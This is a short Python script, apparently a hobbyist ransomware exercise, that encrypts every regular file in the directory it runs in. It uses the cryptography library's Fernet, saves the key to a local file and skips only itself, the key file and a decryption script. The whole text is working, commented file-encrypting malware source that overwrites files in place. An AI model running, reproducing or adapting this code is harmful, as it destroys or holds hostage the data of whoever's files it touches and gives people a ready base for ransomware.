import os #We will need this to access all the files
from cryptography.fernet import Fernet  #This is how we are going to encrypt the files read more at https://cryptography.io/en/latest/fernet/

files = [] #Just making an empty list where all the files we want to encrypt will go

for file in os.listdir():
    if file == "GotYourFiles.py" or file == "supersecretkey.key" or file == "GetThemBack.py": #We want to make sure that the .py file isn't included in the list as well as the file containing the key
        continue                                                                              #Also going to include the decryption file for testing purposes
    if os.path.isfile(file): #We also want to make sure that we are just dealing with individual files and not directories
        files.append(file)
#print(files) Used for testing

key = Fernet.generate_key() #Generating an encryption key

with open("supersecretkey.key","wb") as thekey: #Writing the key in a separate file
        thekey.write(key)

for file in files:
    with open(file, "rb") as thefile: #Reading and encrypting the contents of the files
            contents = thefile.read()
            encr_contents = Fernet(key).encrypt(contents)
            with open(file, "wb") as thefile:
                    thefile.write(encr_contents)

                    #Just like that we are done and the script should do it's job